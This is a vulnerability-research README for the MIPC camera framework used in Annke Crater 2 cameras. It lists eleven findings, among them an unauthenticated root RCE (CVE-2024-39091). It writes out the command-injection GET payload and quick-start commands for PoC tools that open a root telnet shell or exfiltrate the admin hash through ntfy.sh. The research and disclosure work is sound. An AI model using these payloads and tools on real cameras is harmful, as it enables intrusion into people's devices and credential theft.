# MIPC / Annke Crater 2 (f300) — Security Audit

Reverse engineering and vulnerability research on the **MIPC** IP-camera framework
(used by Annke Crater 2 / F300 and other brands), covering firmware `v5.3.3.x` (SoC
`fh8626`) and `v5.4.1.x` (SoC `fh8852v201` / `fh885x`).

The target camera had its **UART pads destroyed**, so there was no serial console and
no hardware flash access. All work was performed **over the network** — see
[`docs/UART_PADS.md`](docs/UART_PADS.md).

> ⚠️ **Research / educational use only.** Only test devices you own or are authorized
> to test. Passwords, Wi-Fi keys and personal identifiers have been redacted from this
> repository.

> 📦 **No firmware is distributed here.** Firmware binaries and download locations are
> intentionally not included.

---

## Key findings

| ID | Finding | Affected |
|----|---------|----------|
| V1 | **Unauthenticated RCE (root)** via `ccm_debug_m` → `update_wireless`: no password check and `system("echo %s >> /mnt/mtd/wireless_cfg")` on attacker-controlled input | `v5.3.3.x`, `v5.4.1.x` → **CVE-2024-39091** |
| V2 | `ccm_info_get` / `ccm_segs_get` / `ccm_ipcs_get` / `ccm_notify` disclose SN, nickname, version and streams **without authentication** | all tested |
| V3 | Weak crypto: ~120-bit DH, DES-CBC with `key = md5(share_key)[:8]` and zero IV, unsalted MD5 password hashes | all tested |
| V4 | **Admin login without the plaintext password** (requires prior access to the stored hash): the raw `md5(password)` is stored in `/mnt/mtd/ipc_data/dps/cacs/61646d696e02`; a `cacs_login_req` can be built from it | `v5.4.1.x` |
| V5 | Deterministic root/debug password (`mpass_calc`) derived from device ID + account hashes → reproducible | `v5.3.3.x` |
| V6 | Debug telnet on port 9527 enabled by `/mnt/mtd/flag_debug_telnet`; root password equals the boot-time debug password | `v5.3.3.x` |
| V7 | Unverified `dev_init.sh` persistence: `/mnt/mtd/flag_debug_dev_init_no_verify` makes `rc.devup` execute the flashed script as-is | `v5.3.3.x` |
| V8 | Firmware package signature (RSA-2048) — public key embedded, private key held by vendor | all tested |
| V9 | **NAT exfiltration channel**: busybox `wget` has no TLS, but plain-HTTP `ntfy.sh` is reachable → usable on devices whose only exposed port is HTTP | `v5.4.1.x` |
| V10 | Cloud gateway `cmipcgw_get_req` answers **without authentication** and discloses server assignment, relay/HTTPS and debug endpoints plus feature flags for any username/SN | cloud |
| V11 | `ccms_crc_seed_get_req` is an **unauthenticated 8-bit CRC oracle** over per-device `server_pass` state (arbitrary SN, brute-forceable in ≤256 requests, no rate limit observed) | cloud |

### Patch status

- CVE-2024-39091 was fixed in MIPC framework **`v5.4.1.240424171021`** (ASEC advisory,
  Aug 2024; credited to Joern / [mipc_vulnerability](https://joerngermany.github.io/mipc_vulnerability/)).
- The newest build observed in the field is **`v5.4.1.240223135121`** (2024-02-23),
  which still contains `update_wireless`.
- No `v5.4.2+`, `v5.5` or `v6.x` is publicly known as of December 2026; the vendor
  cloud does not offer the April 2024 fix over the air.

### First-use password policy

- MIPC **forces the user to set a new admin password during initial setup**; a new
  device is not left with a usable factory-default credential.
- This is why default-credential checks usually fail on commissioned units.
- V4 is **not a remote bypass by itself**: it requires prior file access (V1 or a
  flash dump). With the stored MD5 you can build a valid API session without knowing
  the plaintext password.

---

## Repository layout

```
README.md
docs/
  RE_MIPC.md          Protocol, crypto, vulnerability analysis and function map (v5.3.3)
  V54_NOTES.md        v5.4.1 (fh885x) research: auth bypass, package layout, NAT exfil
  CLOUD_NOTES.md      MIPC cloud protocol: gateway leak, CRC oracle, account/nid crypto, vbox
  UART_PADS.md        Case study: destroyed UART pads → network-only rooting
  DUMP_MANIFEST.md    Integrity manifest of the v5.3.3 flash dump
tools/                Python PoCs and analysis scripts
```

---

## Quick start

```bash
pip install requests pycryptodome pyelftools capstone PySquashfsImage

# 1. Unauthenticated RCE → open a root shell on telnet 9555
python tools/v54_probe_host.py <camera-ip> 80

# 2. Same, but for cameras behind NAT (exfiltrate the admin md5 via ntfy.sh)
python tools/v54_exfil_probe.py <camera-ip> <http-port>

# 3. Login using the stored md5 and query the device for update status
python tools/v54_upgrade.py            # edit IP/SN/md5 at the top

# 4. Extract a file over the root shell using hexdump (no base64/nc needed)
python tools/grab_hex.py "/mnt/mtd/pkgs/project-*/project.bin" project.bin 150
```

The RCE payload is a single GET request:

```
GET /ccm/ccm_debug_m.js?hfrom_handle=1&password=x&method=update_wireless
    &args__x_countz_=1&args=%3B<command>%3B%23
```

(sent through `mipc.obj_2_url`; see `tools/mipc.py` for DH, `nid`, DES and URL encoding).

### Selected tools

| Script | Purpose |
|--------|---------|
| `tools/mipc.py` | MIPC protocol client: DH, `make_nid`, DES login, URL encoding |
| `tools/v54_probe_host.py` | Full RCE → telnetd → login → update check chain |
| `tools/v54_exfil_probe.py` | RCE → ntfy.sh exfil → DES login → update check |
| `tools/v54_login_raw.py` | Login by sending the stored admin MD5 directly |
| `tools/v54_upgrade.py` | `ccm_upgrade_get` query with a stolen session |
| `tools/grab_hex.py` | File extraction over a shell with only `hexdump` |
| `tools/upgrade_check.py` | Generic update-check client |
| `tools/v54_strings.py`, `tools/v54_debug_methods.py` | Binary string and debug-method mining |

---

## Credits & references

- CVE-2024-39091 — [NVD](https://nvd.nist.gov/vuln/detail/CVE-2024-39091)
- Joern, *MIPC Camera Firmware Vulnerability* — <https://joerngermany.github.io/mipc_vulnerability/>
- ASEC advisory (2024-08-19) — <https://asec.ahnlab.com/en/82514>

## License

MIT — see [`LICENSE`](LICENSE).
